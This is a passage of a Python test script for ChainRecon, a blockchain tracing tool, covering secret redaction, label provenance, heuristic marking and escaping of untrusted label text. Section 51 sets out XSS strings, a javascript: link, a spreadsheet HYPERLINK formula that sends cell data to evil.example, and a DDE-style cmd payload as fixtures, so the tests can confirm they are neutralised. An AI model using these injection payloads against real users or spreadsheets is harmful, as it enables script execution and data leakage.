    check("without a Unicode font the PDF error says what to install", "DejaVu" in font36, font36)
real_avail36 = pdf36.available
pdf36.available = lambda: False
try:
    try:
        ev36.render_pdf(doc36, "en")
        miss36 = "rendered"
    except pdf36.PdfError as e:
        miss36 = str(e)
    # ChainRecon is installed from its folder, not PyPI: the hint names the local extra
    check("without fpdf2 the PDF error names the extra to install", '".[pdf]"' in miss36, miss36)
    paths36 = ev36.write(dict(doc36), Path(tempfile.mkdtemp()), "en")
    check("without fpdf2 the pack is still saved, without the PDF",
          [p.suffix for p in paths36] == [".html", ".md", ".json"])
finally:
    pdf36.available = real_avail36

# ---------------------------------------------------------------- secrets in error text
section("37. no API key or private endpoint secret in error text")
# A failed request's error carries its URL; Etherscan's key is a URL parameter and
# private RPC endpoints hold their key in the query or the path.
from chainrecon import config as config37
SECRET_ENV37 = {"ETHERSCAN_API_KEY": "SECRETKEY123", "TRONGRID_API_KEY": "abc",
                "CHAINRECON_SOLANA_RPC": "https://rpc.example/?api-key=SECRETSOL",
                "CHAINRECON_ETH_RPC": "https://mainnet.example/v3/SECRETETH"}
saved_env37 = {k: os.environ.get(k) for k in SECRET_ENV37}
os.environ.update(SECRET_ENV37)
real_key37 = config37.ETHERSCAN_API_KEY
config37.ETHERSCAN_API_KEY = "SECRETKEY123"
try:
    r37 = config37.redact
    check("a configured key value is removed",
          "SECRETKEY123" not in r37("failed: something SECRETKEY123 else"))
    check("apikey=, api-key= and token= values become ***",
          r37("u?apikey=abc123&x=1 v?api-key=def456 w?token=ghi789") ==
          "u?apikey=***&x=1 v?api-key=*** w?token=***")
    check("a custom RPC secret is removed from a full URL",
          "SECRETETH" not in r37("for url: https://mainnet.example/v3/SECRETETH"))
    check("…and from the bare path a connection error shows",
          "SECRETETH" not in r37("Max retries exceeded with url: /v3/SECRETETH (Caused by"))
    check("a key value shorter than 6 characters is left alone",
          r37("abc is not touched") == "abc is not touched")
    public37 = "mempool.space request failed: Max retries exceeded with url: /api/address/bc1qxyz/txs"
    check("a public URL is unchanged", r37(public37) == public37, r37(public37))

    import traceback as tb37
    import requests as rq37
    from chainrecon.fetchers import etherscan as es37, solana as sol37, bitcoin as btc37
    from chainrecon.fetchers import http as http37
    from chainrecon import freeze as fz37, webapp as web37, report as rep37
    ES_URL37 = "https://api.etherscan.io/v2/api?chainid=1&apikey=SECRETKEY123&module=account"

    class Bad502:
        status_code, url, reason = 502, ES_URL37, "Bad Gateway"
        def raise_for_status(self):
            raise rq37.HTTPError(f"502 Server Error: Bad Gateway for url: {self.url}", response=self)

    def no_connection(url):
        def fail(*a, **k):
            raise rq37.ConnectionError(f"HTTPSConnectionPool(host='{url.split('/')[2]}', port=443): "
                                       f"Max retries exceeded with url: /{url.split('/', 3)[3]}")
        return fail

    def full_text(e):                       # what a traceback would print, chained causes included
        return "".join(tb37.format_exception(type(e), e, e.__traceback__))

    real_get37, real_post37 = rq37.get, rq37.post
    real_rj37, real_sol_rpc37, real_eth_rpc37 = http37.request_json, sol37.RPC, fz37.ETH_RPC
    try:
        # 2.1 Etherscan: HTTP error and no connection
        rq37.get = lambda *a, **k: Bad502()
        try:
            es37.get_balance("0x" + "37" * 20, "eth")
            got = None
        except es37.EtherscanError as e:
            got = e
        check("Etherscan HTTP 502: the error names Etherscan and 502, without the key",
              got is not None and "Etherscan" in str(got) and "502" in str(got)
              and "SECRETKEY123" not in full_text(got), str(got))
        rq37.get = no_connection(ES_URL37)
        try:
            es37.get_balance("0x" + "38" * 20, "eth")
            got = None
        except es37.EtherscanError as e:
            got = e
        check("Etherscan unreachable: no key in the error or its traceback",
              got is not None and "SECRETKEY123" not in full_text(got), got and full_text(got)[-200:])

        # 2.2 Solana with a private endpoint
        sol37.RPC = SECRET_ENV37["CHAINRECON_SOLANA_RPC"]
        http37.request_json = no_connection(sol37.RPC)
        try:
            sol37._rpc("getBalance", ["So11111111111111111111111111111111111111112"])
            got = None
        except sol37.SolanaError as e:
            got = e
        check("Solana RPC unreachable: the api-key in the endpoint is not shown",
              got is not None and "Solana RPC request failed" in str(got)
              and "SECRETSOL" not in full_text(got), str(got))

        # 2.4 public endpoints keep their host and path
        http37.request_json = no_connection("https://mempool.space/api/address/bc1qxyz")
        try:
            btc37._get("/address/bc1qxyz", chain="btc")
            got = None
        except btc37.BitcoinError as e:
            got = e
        check("mempool.space unreachable: host and path are still shown",
              got is not None and "mempool.space" in str(got) and "/api/address/bc1qxyz" in str(got),
              str(got))
        http37.request_json = real_rj37

        # 2.3 freeze check against a private Ethereum node
        fz37.ETH_RPC = SECRET_ENV37["CHAINRECON_ETH_RPC"]
        rq37.post = no_connection(fz37.ETH_RPC)
        usdt37 = next(e for e in fz37.check("0x" + "39" * 20, "eth") if e["token"] == "USDT")
        check("freeze check: the private node's key is not in the entry's error",
              bool(usdt37.get("error")) and "SECRETETH" not in usdt37["error"], usdt37.get("error"))

        # 3.1 end to end: web API and case file with Etherscan failing
        rq37.get = lambda *a, **k: Bad502()
        c37 = web37.create_app().test_client()
        resp37 = c37.get("/api/profile?address=0x" + "3a" * 20 + "&chain=eth",
                         headers={"Sec-Fetch-Site": "same-origin"})
        check("/api/profile: 400 with an error that does not contain the key",
              resp37.status_code == 400 and "SECRETKEY123" not in resp37.get_data(as_text=True),
              resp37.get_data(as_text=True)[:200])
        data37, raw37, digest37 = rep37.build("0x" + "3b" * 20, "eth", 1, 1, None)
        html37 = rep37.render_html(data37, raw37, digest37, None)
        check("case file: the errors section is filled but holds no key",
              bool(data37["errors"]) and "SECRETKEY123" not in raw37 and "SECRETKEY123" not in html37,
              str(data37["errors"])[:200])
    finally:
        rq37.get, rq37.post = real_get37, real_post37
        http37.request_json, sol37.RPC, fz37.ETH_RPC = real_rj37, real_sol_rpc37, real_eth_rpc37
finally:
    config37.ETHERSCAN_API_KEY = real_key37

# (os.environ is restored at the end of this section)
for k, v in saved_env37.items():
    if v is None:
        os.environ.pop(k, None)
    else:
        os.environ[k] = v

section("48. Elliptic++ benchmark (tools/elliptic_benchmark.py): aggregates only, no network")
import importlib.util as ilu48
import json as json48
spec48 = ilu48.spec_from_file_location("elliptic_benchmark", Path("tools") / "elliptic_benchmark.py")
eb48 = ilu48.module_from_spec(spec48)
spec48.loader.exec_module(eb48)
dir48 = Path(tempfile.mkdtemp())
data48 = dir48 / "EllipticPlusPlus" / "Actors Dataset"
data48.mkdir(parents=True)
A48 = {i: f"1Fixture48Addr{i}xxxxxxxxxxxxxxxxx" for i in range(1, 8)}   # invented
(data48 / "wallets_classes.csv").write_text(
    "address,class\n" + "".join(f"{A48[i]},{c}\n" for i, c in
                                  [(1, 1), (2, 1), (3, 2), (4, 2), (5, 3), (6, 2), (7, 1)]))
(data48 / "AddrTx_edgelist.csv").write_text(
    "input_address,txId\n" + "".join(f"{A48[i]},{t}\n" for i, t in
                                       [(1, 101), (2, 101), (3, 102), (4, 102), (5, 102),
                                        (6, 103), (7, 103), (1, 104)]))
(data48 / "AddrAddr_edgelist.csv").write_text(
    "input_address,output_address\n" + f"{A48[3]},{A48[7]}\n{A48[2]},{A48[1]}\n{A48[6]},{A48[6]}\n")
real_get48, real_db48 = labels.requests.get, bulk31.DB_PATH
bulk31.DB_PATH = dir48 / "bulk_labels.sqlite"
bulk31._reset()
asked48 = []
def get48(url, *a, **k):
    asked48.append(url)
    raise labels.requests.ConnectionError("no network in section 48")
labels.requests.get = get48
try:
    for ds48, row48 in (("fixture-scam48", {"key": A48[7], "name": "Fixture ransomware", "type": "scam"}),
                        ("fixture-ex48", {"key": A48[3], "name": "Fixture Exchange", "type": "exchange"})):
        bulk31.replace_dataset(
            {"dataset": ds48, "title": ds48, "source": "fixture", "source_kind": "community",
             "url": "", "licence": "fixture", "imported_at": "2026-11-17"},
            [{**row48, "chain": "btc", "category": row48["type"], "upstream": "", "lastmod": "",
              "confidence": "", "strength": 2, "kind": "attribution", "actor": ""}])
    labels._KNOWN.clear()
    r48 = eb48.benchmark(dir48)
    check("Elliptic++ files are found in a nested folder and classes counted",
          r48["addresses"] == {"illicit": 3, "licit": 3, "unknown": 1}, str(r48["addresses"]))
    lab48 = r48["labels"]
    check("labels: type × class table and risky labels scored against illicit",
          lab48["labelled"] == 2 and lab48["by_type"]["scam"]["illicit"] == 1
          and lab48["by_type"]["exchange"]["licit"] == 1
          and lab48["risky_label_as_predictor"]["precision"] == 1.0
          and lab48["risky_label_as_predictor"]["recall"] == round(1 / 3, 4), str(lab48))
    cl48 = r48["clustering"]
    check("common-input clusters: sizes and one cluster mixing illicit and licit",
          cl48["clusters"] == 3 and cl48["largest_cluster"] == 3
          and cl48["clusters_with_2_classed"] == 3 and cl48["mixed_illicit_and_licit"] == 1, str(cl48))
    se48 = cl48["seeded_by_elliptic_illicit"]
    check("cluster seeded by Elliptic's illicit: leave-one-out precision and recall",
          (se48["true_positive"], se48["false_positive"], se48["false_negative"]) == (2, 1, 1)
          and se48["base_rate"] == 0.5, str(se48))
    check("cluster seeded by ChainRecon's risky labels: the licit co-signer is a false positive",
          (cl48["seeded_by_chainrecon_labels"]["true_positive"],
           cl48["seeded_by_chainrecon_labels"]["false_positive"]) == (0, 1),
          str(cl48["seeded_by_chainrecon_labels"]))
    ex48 = r48["exposure"]
    check("one-hop exposure: self-payments ignored, both directions count",
          ex48["edges"] == 2
          and (ex48["seeded_by_elliptic_illicit"]["true_positive"],
               ex48["seeded_by_elliptic_illicit"]["false_positive"]) == (2, 1)
          and ex48["seeded_by_chainrecon_labels"]["false_positive"] == 1, str(ex48))
    cap48 = eb48.benchmark(dir48, use_labels=False, max_inputs=2)
    check("--max-inputs leaves out wide transactions; --no-labels skips the label database",
          cap48["clustering"]["left_out_over_max_inputs"] == 1 and cap48["clustering"]["clusters"] == 2
          and "labels" not in cap48 and "seeded_by_chainrecon_labels" not in cap48["clustering"],
          str(cap48["clustering"]))
    out48 = dir48 / "out.json"
    import io as io48, contextlib as cl48m
    buf48 = io48.StringIO()
    with cl48m.redirect_stdout(buf48):
        rc48 = eb48.main([str(dir48), "--json", str(out48)])
    text48 = buf48.getvalue() + out48.read_text()
    check("report and JSON hold aggregates only: no address, the non-commercial terms stated",
          rc48 == 0 and not any(a in text48 for a in A48.values())
          and "non-commercial research only" in text48 and "precision 100.0%" in text48
          and json48.loads(out48.read_text())["addresses"]["illicit"] == 3, buf48.getvalue()[:400])
    check("no network is used", not asked48, str(asked48))
    err48 = io48.StringIO()
    with cl48m.redirect_stderr(err48):
        rc48b = eb48.main([str(dir48 / "missing")])
    check("a folder without the Actors Dataset is an error, exit 2",
          rc48b == 2 and "is not a folder" in err48.getvalue(), err48.getvalue())
finally:
    labels.requests.get, bulk31.DB_PATH = real_get48, real_db48
    bulk31._reset()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- heuristics stay apart
section("49. Heuristic results are marked and never become labels (task 3.2)")
import json as json49, pathlib as pathlib49
from chainrecon import heuristics, report as report49, investigate as inv49, funder as funder49
from chainrecon.labels import bulk as bulk49, audit as audit49
try:
    heuristics.mark({}, "guesswork")
    check("an unknown heuristic method is refused", False)
except ValueError:
    check("an unknown heuristic method is refused", True)
labels._KNOWN.clear()
before49 = (bulk49.imported_count(), labels.lookup(HOP))
chains.transfers, prices.native_price = report_history, (lambda c="eth": None)
try:
    paths49 = report49.generate(SUBJ, "btc", 3, 3, pathlib49.Path(os.environ["CHAINRECON_HOME"]) / "reports49")
    d49 = json49.loads(paths49["json"].read_text(encoding="utf-8"))
    off49 = [f for f in d49["key_findings"] if f["address"] == HOP]
    check("an off-ramp finding is marked heuristic with its method, the exchange as company",
          len(off49) == 1 and off49[0]["kind"] == "heuristic" and off49[0]["method"] == "offramp-forwarding"
          and off49[0]["company"] == "Binance" and "heuristic: offramp-forwarding" in off49[0]["label"],
          str(off49))
    from chainrecon import trace as trace49
    att49 = [f for f in trace49.build(HOP, "btc", 2, 3)[1] if f["address"] == BINANCE_COLD]
    check("a finding from a label is an attribution",
          att49 and att49[0]["kind"] == "attribution", str(att49))
    check("the off-ramp address stays unlabelled: no label, risk 0, no source, nothing imported",
          labels.lookup(HOP) is None and labels.type_of(HOP) == "unknown" and labels.risk_score(HOP) == 0
          and not audit49.evidence(HOP).get("sources") and (bulk49.imported_count(), labels.lookup(HOP)) == before49,
          str((labels.lookup(HOP), audit49.evidence(HOP).get("sources"))))
    md49 = paths49["md"].read_text(encoding="utf-8")
    html49 = paths49["html"].read_text(encoding="utf-8")
    check("Markdown and HTML case files name the method next to the off-ramp",
          "offramp (heuristic: offramp-forwarding)" in md49 and "heuristic: offramp-forwarding" in html49,
          md49[md49.find("## Key findings"):][:300])
    only49 = {"address": SUBJ, "chain": "btc", "exchanges": off49, "mixers": [], "sanctioned": [], "bridges": [], "poisoning": [],
              "freeze": [], "funding": [], "offramp": None}
    g49 = inv49.build_guidance(only49)
    check("guidance from an off-ramp alone says it is a heuristic and names the company",
          "heuristic (offramp-forwarding)" in g49["headline"] and "Contact Binance" in g49["steps"][0]["title"],
          g49["headline"][:200])
    check("the HTML case file says the funds 'probably' reach the exchange, not as fact",
          "The funds probably reach Binance" in html49 and "The funds reach Binance" not in html49
          and "not labelled" in html49)
    check("the case-file headline for an off-ramp alone says heuristic, not a label",
          "heuristic: offramp-forwarding, not a label" in report49._headline(off49), report49._headline(off49))
finally:
    chains.transfers, prices.native_price = real_transfers, real_price

chains.transfers = lambda addr, chain="eth", limit=1000, oldest_first=False, asset=None, **kw: \
    sorted(hist24.get(addr, []), key=lambda r: r["timestamp"], reverse=not oldest_first) if asset is None else []
try:
    hops49 = funder49.funding_chain(A1, "eth", 2)
    check("first-funder hops are marked heuristic: first-funder",
          hops49 and all(h["kind"] == "heuristic" and h["method"] == "first-funder" for h in hops49), str(hops49))
    gc49 = gascluster.cluster(A1, "eth")
    check("a gas-funding cluster is marked heuristic and its siblings get no label from it",
          gc49["kind"] == "heuristic" and gc49["method"] == "gas-funding"
          and all(s["label"] == labels.label_of(s["address"]) == "" for s in gc49["siblings"])
          and labels.lookup(A2) is None, str(gc49)[:200])
    try:
        from chainrecon import webapp as web49
        j49 = web49.create_app().test_client().get(f"/api/funder?address={A1}&chain=eth").get_json()
        check("/api/funder JSON carries kind and method on every hop",
              j49["hops"] and all(h.get("kind") == "heuristic" and h.get("method") == "first-funder"
                                  for h in j49["hops"]), str(j49)[:200])
    except ImportError:
        print("  SKIP  Flask is not installed")
finally:
    chains.transfers = real_transfers
labels._KNOWN.clear()


# ---------------------------------------------------------------- provenance in case files
section("50. Case files and evidence packs carry label provenance; weak labels marked (task 3.3)")
import json as json50, pathlib as pathlib50
from chainrecon import report as report50, evidence as ev50, drain as drain50
from chainrecon.labels import bulk as bulk50, audit as audit50, tronscan as ts50
dir50 = pathlib50.Path(tempfile.mkdtemp())
real50 = (bulk50.DB_PATH, chains.transfers, prices.native_price, drain50.check)
bulk50.DB_PATH = dir50 / "bulk_labels.sqlite"
bulk50._reset()
try:
    meta50 = lambda ds, kind, lic: {"dataset": ds, "title": ds, "source": "fixture", "source_kind": kind,
                                    "url": "", "licence": lic, "imported_at": "2026-11-18"}
    bulk50.replace_dataset(meta50("fixture-weak50", "community", "CC BY 4.0"), [
        {"key": HOP, "chain": "btc", "name": "Fixture | Phish 50", "type": "scam", "category": "phishing",
         "upstream": "https://example.org/r50?<b>x</b>", "lastmod": "2026-10-01", "confidence": "web_crawl",
         "strength": 1, "kind": "attribution", "actor": "", "licence": "CC BY 4.0", "imported_at": "2026-11-18",
         "sanction": json50.dumps({"list": "OFAC", "date": "2022-08-08", "name": "Fixture SDN"})}])
    bulk50.replace_dataset(meta50("fixture-heur50", "research", "MIT"), [
        {"key": HOP, "chain": "btc", "name": "Fixture cluster", "type": "exchange", "category": "",
         "upstream": "", "lastmod": "", "confidence": "heuristic", "strength": 1, "kind": "heuristic",
         "actor": ""}])
    labels._KNOWN.clear()
    p50 = audit50.provenance(HOP)
    check("provenance: the shown label is the weak dataset's, with its licence and dates; heuristic row not 'also listed'",
          p50["known"] and p50["weak"] and p50["match"] == "exact"
          and p50["shown_source"]["dataset"] == "fixture-weak50" and p50["shown_source"]["licence"] == "CC BY 4.0"
          and "imported 2026-11-18, upstream date 2026-10-01" in p50["note"] and "weak source" in p50["note"]
          and "strength 1/3 (community)" in p50["note"] and "fixture-heur50" not in p50["note"]
          and p50["sanctions"], p50.get("note"))
    pb50 = audit50.provenance(BINANCE_COLD)
    check("a curated known.json label is not weak and names known.json",
          pb50["known"] and not pb50["weak"] and "dataset known.json" in pb50["note"], pb50.get("note"))
    TAG50 = "TTaggedTaggedTaggedTaggedTagged150"
    ts50._load()[TAG50] = {"at": time.time(), "day": "2026-11-18", "label": {"name": "Bybit-Hot", "type": "exchange"}}
    pt50 = audit50.provenance(TAG50)
    check("an explorer tag shown by lookup has provenance too (match explorer-tag)",
          pt50["known"] and pt50["match"] == "explorer-tag" and "Tronscan" in pt50["note"]
          and "strength 2/3 (explorer-tag)" in pt50["note"], pt50.get("note"))
    ts50._load().pop(TAG50, None)

    chains.transfers, prices.native_price = report_history, (lambda c="eth": None)
    paths50 = report50.generate(SUBJ, "btc", 3, 3, dir50 / "reports")
    d50 = json50.loads(paths50["json"].read_text(encoding="utf-8"))
    md50 = paths50["md"].read_text(encoding="utf-8")
    html50 = paths50["html"].read_text(encoding="utf-8")
    ev50j = d50["label_evidence"]
    check("JSON case file: every labelled node has provenance; the weak one is marked weak",
          ev50j[HOP]["weak"] and ev50j[HOP]["shown_source"]["licence"] == "CC BY 4.0"
          and not ev50j[BINANCE_COLD]["weak"]
          and all(n["id"] in ev50j for n in d50["graph"]["nodes"] if n.get("label")), str(list(ev50j))[:200])
    check("JSON case file: the sanctions claim of another dataset is carried as a note",
          any("listed by OFAC per fixture-weak50" in n for n in ev50j[HOP]["sanctions"]), str(ev50j[HOP]["sanctions"]))
    check("Markdown: a provenance section with dataset and licence, weak label marked, pipe escaped",
          "## Where each label comes from" in md50 and "dataset fixture-weak50" in md50 and "licence CC BY 4.0" in md50
          and "Fixture \\| Phish 50 (scam) **(weak source)**" in md50
          and "## Sanctions claims not on the current list" in md50, md50[md50.find("## Where"):][:500])
    check("Markdown: key findings mark the weak label",
          "Fixture \\| Phish 50 (weak source) |" in md50, md50[md50.find("## Key"):][:300])
    check("HTML: provenance table, weak pill, sanctions note; imported text escaped",
          "Where each label comes from" in html50 and "<span class='pill'>weak source</span>" in html50
          and "licence CC BY 4.0" in html50 and "Sanctions claims not on the current list" in html50
          and "<b>x</b>" not in html50 and "&lt;b&gt;x&lt;/b&gt;" in html50
          and "Fixture | Phish 50 (weak source)" in html50, "")

    drain50.check = lambda address, chain, limit=1000: {
        "address": SUBJ, "chain": "btc", "verdict": "drained", "reasons": [], "to": HOP,
        "to_label": labels.label_of(HOP), "to_type": "scam", "start": T0, "end": T0 + 60, "transfers": 1,
        "assets": {"BTC": 1.5}, "nfts": 0, "other_wallets_same_hour": 0, "resweeps": 0,
        "drain_txs": [{"timestamp": T0, "value": 1.5, "symbol": "BTC", "hash": "aa" * 32}],
        "next": [{"exchange_address": BINANCE_COLD, "exchange": labels.label_of(BINANCE_COLD), "memo": "50505",
                  "value": 1.4, "txs": 1, "symbol": "BTC", "last_ts": T0 + 600, "hash": "bb" * 32, "from": HOP}]}
    chains.transfers = lambda *a, **k: []
    doc50 = ev50.build(SUBJ, "btc")
    en50, ru50 = ev50.render_markdown(doc50, "en"), ev50.render_html(doc50, "ru")
    check("evidence pack JSON carries provenance for the receiving address and the exchange",
          set(doc50["label_evidence"]) == {HOP, BINANCE_COLD} and doc50["label_evidence"][HOP]["weak"],
          str(list(doc50["label_evidence"])))
    check("evidence pack (en): the weak label is marked where it is named and in the provenance list",
          f"to {HOP} (Fixture \\| Phish 50, weak source)" in en50 and "## Where the labels come from" in en50
          and "(**weak source**): dataset fixture-weak50" in en50 and "listed by OFAC per fixture-weak50" in en50
          and "dataset known.json" in en50, en50[en50.find("## Where the"):][:600])
    check("evidence pack (ru): the section and the weak marker are in Russian; imported text escaped",
          "Откуда взяты метки" in ru50 and "слабый источник" in ru50 and "<b>x</b>" not in ru50, "")
    check("an evidence pack without provenance (built before task 3.3) still renders",
          "Where the labels come from" not in ev50.render_markdown({k: v for k, v in doc50.items()
                                                                    if k != "label_evidence"}, "en"))
finally:
    bulk50.DB_PATH, chains.transfers, prices.native_price, drain50.check = real50
    bulk50._reset()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- untrusted label text
section("51. Imported label text is untrusted: escaped in HTML/Markdown/terminal, neutralised in CSV (task 3.4)")
import csv as csv51, io as io51, json as json51, pathlib as pathlib51, xml.etree.ElementTree as et51
from typer.testing import CliRunner as Runner51
from chainrecon import (report as report51, evidence as ev51, drain as drain51, export as export51,
                        analysis as an51, investigate as inv51, untrusted, cli as cli51)
from chainrecon.labels import bulk as bulk51
dir51 = pathlib51.Path(tempfile.mkdtemp())
real51 = (bulk51.DB_PATH, chains.transfers, prices.native_price, drain51.check)
bulk51.DB_PATH = dir51 / "bulk_labels.sqlite"
bulk51._reset()
EVIL51 = ('<script>alert(51)</script> [bold]boom[/bold] [click](https://evil.example) '
          '| x | \x1b[2J`code`')
FORMULA51 = '=HYPERLINK("https://evil.example/?"&A1,"open")'
try:
    bulk51.replace_dataset({"dataset": "fixture-evil51", "title": "evil", "source": "fixture",
                            "source_kind": "community", "url": "", "licence": "CC0",
                            "imported_at": "2026-11-19"}, [
        {"key": HOP, "chain": "btc", "name": EVIL51, "type": "scam", "category": "<img src=x onerror=alert(1)>",
         "upstream": "javascript:alert(51)", "lastmod": "", "confidence": "web_crawl", "strength": 1,
         "kind": "attribution", "actor": "", "licence": "CC0", "imported_at": "2026-11-19"}])
    labels._KNOWN.clear()
    shown51 = labels.label_of(HOP) or ""
    check("import strips terminal control codes from label text; markup is kept as data",
          "\x1b" not in shown51 and "<script>alert(51)</script>" in shown51, repr(shown51))

    chains.transfers, prices.native_price = report_history, (lambda c="eth": None)
    paths51 = report51.generate(SUBJ, "btc", 3, 3, dir51 / "reports")
    html51 = paths51["html"].read_text(encoding="utf-8")
    md51 = paths51["md"].read_text(encoding="utf-8")
    fence51 = md51[md51.find("## Fund-flow trace"):md51.find("## Methodology")]
    md51 = md51.replace(fence51, "")        # inside the code block the label is literal text
    check("case file HTML: label, category and upstream escaped; no script, no javascript: link",
          "<script>alert(51)" not in html51 and "&lt;script&gt;alert(51)&lt;/script&gt;" in html51
          and "<img src=x" not in html51 and 'href="javascript:' not in html51
          and "href='javascript:" not in html51 and "javascript:alert(51)" in html51, "")
    check("case file Markdown: no raw HTML, link or extra table cell from the label",
          "<script>" not in md51 and "\\<script\\>alert(51)\\</script\\>" in md51
          and "[click](https://evil.example)" not in md51 and "\\[click\\](https://evil.example)" in md51
          and "\\| x \\|" in md51 and "\x1b" not in md51
          and fence51.count("```") == 2 and "<script>alert(51)" in fence51, md51[md51.find("## Where"):][:400])
    gm51 = inv51.guidance_markdown({"guidance": {"headline": "h", "warning": "w", "expectation": "e",
                                                 "steps": [{"title": f"Contact {EVIL51}", "body": "a\nb <c>",
                                                            "urgent": True}]}})
    check("guidance Markdown escapes a step title built from a label",
          "<script>" not in gm51 and "**Contact \\<script\\>" in gm51 and "b \\<c\\>" in gm51, gm51)
    check("a fenced block cannot be closed by text inside it",
          untrusted.fence("a\n```\nb").startswith("````\n") and untrusted.fence("x").startswith("```\n"))

    drain51.check = lambda address, chain, limit=1000: {
        "address": SUBJ, "chain": "btc", "verdict": "drained", "reasons": [], "to": HOP,
        "to_label": labels.label_of(HOP), "to_type": "scam", "start": T0, "end": T0 + 60, "transfers": 1,
        "assets": {"BTC": 1.5}, "nfts": 0, "other_wallets_same_hour": 0, "resweeps": 0,
        "drain_txs": [{"timestamp": T0, "value": 1.5, "symbol": "BTC", "hash": "aa" * 32}],
        "next": [{"exchange_address": BINANCE_COLD, "exchange": labels.label_of(BINANCE_COLD),
                  "memo": "<b>51</b>", "value": 1.4, "txs": 1, "symbol": "BTC", "last_ts": T0 + 600,
                  "hash": "bb" * 32, "from": HOP}]}
    chains.transfers = lambda *a, **k: []
    doc51 = ev51.build(SUBJ, "btc")
    evh51, evm51 = ev51.render_html(doc51, "en"), ev51.render_markdown(doc51, "ru")
    check("evidence pack HTML and Markdown: label and memo escaped",
          "<script>" not in evh51 and "<b>51</b>" not in evh51 and "&lt;script&gt;" in evh51
          and "<script>" not in evm51 and "<b>51" not in evm51 and "\\<script\\>" in evm51
          and "[click](" not in evm51, "")

    graph51 = {"symbol": "BTC", "direction": "out",
               "nodes": [{"id": SUBJ, "level": 0, "root": True, "type": "unknown"},
                         {"id": HOP, "level": 1, "label": FORMULA51, "type": "scam"},
                         {"id": BINANCE_COLD, "level": 2, "label": "  " + FORMULA51 + "\x00", "type": "exchange"}],
               "edges": [{"from": SUBJ, "to": HOP, "value": 1.5, "tx": 1, "memo": "+cmd|' /C calc'!A0"},
                         {"from": HOP, "to": BINANCE_COLD, "value": -1.4, "tx": 1, "memo": EVIL51}]}
    rows51 = list(csv51.reader(io51.StringIO(export51.to_csv(graph51, "btc"))))
    check("graph CSV: formula labels and memos get a leading apostrophe (also after spaces); amounts stay numbers",
          rows51[1][4] == "'" + FORMULA51 and rows51[2][4].startswith("'  =HYPERLINK") and "\x00" not in rows51[2][4]
          and rows51[1][10].startswith("'+cmd") and rows51[2][6] == "-1.4", str(rows51))
    gml51 = et51.fromstring(export51.to_graphml(graph51, "btc"))
    gexf51 = et51.fromstring(export51.to_gexf(graph51, "btc"))
    ns51 = "{http://graphml.graphdrawing.org/xmlns}"
    texts51 = [d.text for d in gml51.iter(ns51 + "data")]
    check("GraphML and GEXF stay well-formed XML with the label text as data",
          FORMULA51 in texts51 and any(t and "<script>alert(51)</script>" in t for t in texts51)
          and any(n.get("label") == FORMULA51 for n in gexf51.iter("{http://www.gexf.net/1.2draft}node")), "")
    an51.export_csv([{"address": HOP, "hop": 1, "value": 1.0, "txs": 1, "label": "@SUM(1+1)*cmd"},
                     {"address": SUBJ, "hop": 2, "value": 2.0, "txs": 1, "label": "\t=1+1"}],
                    dir51 / "victims.csv", "btc", "BTC")
    vrows51 = list(csv51.reader((dir51 / "victims.csv").open(encoding="utf-8")))
    check("victims CSV (analysis.export_csv) neutralises formula labels",
          vrows51[1][7] == "'@SUM(1+1)*cmd" and vrows51[2][7].startswith("'"), str(vrows51))
    webui51 = (pathlib51.Path(cli51.__file__).parent / "web" / "index.html").read_text(encoding="utf-8")
    check("web UI: the client-side CSV quotes every cell and neutralises formulas after spaces",
          "/^[\\s]*[=+\\-@\\t\\r\\n]/" in webui51 and "s.replace(/\"/g,'\"\"')" in webui51
          and "replace(/,/g,';')" not in webui51, "")

    out51 = Runner51().invoke(cli51.app, ["label", HOP]).output
    why51 = Runner51().invoke(cli51.app, ["labels", "why", HOP]).output
    check("terminal: `label` and `labels why` print rich markup in a label as text",
          "[bold]boom[/bold]" in out51 and "[bold]boom[/bold]" in why51 and "\x1b[2J" not in out51 + why51
          and "javascript:alert(51)" in why51, out51 + why51[:600])
finally:
    bulk51.DB_PATH, chains.transfers, prices.native_price, drain51.check = real51
    bulk51._reset()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- wrong labels: disputed, hidden
section("52. Wrong labels: a disputed curated label sets no risk; imported labels can be hidden locally (task 3.5)")
import json as json52, pathlib as pathlib52
from typer.testing import CliRunner as Runner52
from chainrecon import report as report52, cli as cli52
from chainrecon.labels import bulk as bulk52, audit as audit52
dir52 = pathlib52.Path(tempfile.mkdtemp())
real52 = (bulk52.DB_PATH, bulk52.HIDDEN_PATH, chains.transfers, prices.native_price)
bulk52.DB_PATH, bulk52.HIDDEN_PATH = dir52 / "bulk_labels.sqlite", dir52 / "hidden_labels.json"
bulk52._reset()
bulk52._hidden_cache.clear()
X52 = "bc1qwrong" + "0" * 33          # invented; what the fixtures say about it is invented
try:
    labels._KNOWN.clear()
    labels._load()
    labels._KNOWN[SUBJ] = {"name": "Fixture Drainer 52", "type": "scam", "source": "fixture report",
                           "source_kind": "research",
                           "disputed": {"reason": "owner shows the funds were his own", "issue": "#52",
                                        "since": "2026-11-19"}}
    labels._KNOWN[HOP] = {"name": "Fixture Mixer 52", "type": "mixer", "source": "fixture",
                          "source_kind": "research", "disputed": "wrong mixer tag"}
    hit52 = labels.lookup(SUBJ)
    check("a disputed curated label is shown as disputed, keeps its recorded type, and sets no risk",
          hit52["name"] == "Fixture Drainer 52 (disputed)" and hit52["type"] == "unknown"
          and hit52["claimed_type"] == "scam" and labels.type_of(SUBJ) == "unknown"
          and labels.risk_score(SUBJ) == 0 and labels.risk_score(HOP) == 0
          and labels.disputed_info(labels._KNOWN[HOP]) == {"reason": "wrong mixer tag", "issue": "", "since": ""}
          and labels.company(labels.label_of(SUBJ)) == "Fixture Drainer", str(hit52))
    p52 = audit52.provenance(SUBJ)
    check("provenance note says disputed, the issue, the recorded type and that it is not used for risk",
          p52["disputed"]["issue"] == "#52" and p52["type"] == "unknown"
          and "disputed since 2026-11-19 (issue #52): owner shows the funds were his own" in p52["note"]
          and "recorded as scam, not used for risk until reviewed" in p52["note"]
          and p52["sources"][0]["disputed"]["since"] == "2026-11-19", p52.get("note"))
    a52 = audit52.audit()
    check("labels audit: no shipped label is disputed yet (the list is empty, not missing)",
          a52["disputed"] == [], str(a52["disputed"])[:300])
    out52 = " ".join(Runner52().invoke(cli52.app, ["label", SUBJ]).output.split())
    why52 = " ".join(Runner52().invoke(cli52.app, ["labels", "why", SUBJ]).output.split())
    check("terminal: `label` and `labels why` show the dispute and risk 0",
          "(disputed)" in out52 and "risk 0/100" in out52 and "recorded as scam" in out52
          and "dispute : disputed since 2026-11-19 (issue #52)" in why52
